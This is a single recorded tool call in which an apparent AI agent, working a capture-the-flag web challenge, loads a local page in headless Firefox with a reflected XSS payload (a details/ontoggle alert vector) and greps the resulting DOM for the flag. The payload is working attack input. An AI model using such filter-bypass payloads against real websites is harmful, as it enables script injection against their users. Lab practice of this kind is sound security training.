# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~20s, 获取完整DOM确认payload渲染与flag存在性","directly_call_identifier":"firefox_dump_dom_xss_verify","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"timeout 20 /usr/lib/firefox/firefox --headless --dump-dom \"http://127.0.0.1:32787/page?name=\u003cdetails/open/ontoggle=alert('XSS')\u003e\" \u003e /tmp/xss_dom.html 2\u003e/dev/null; echo \"SIZE=$(wc -c \u003c /tmp/xss_dom.html)\"; grep -ioE '(flag|XSS|alert|ontoggle|details)[^\u003c]{0,100}' /tmp/xss_dom.html | head -20; echo '---INPUT_TAG---'; grep -i 'input.*name' /tmp/xss_dom.html | head -5","timeout":30}}
```

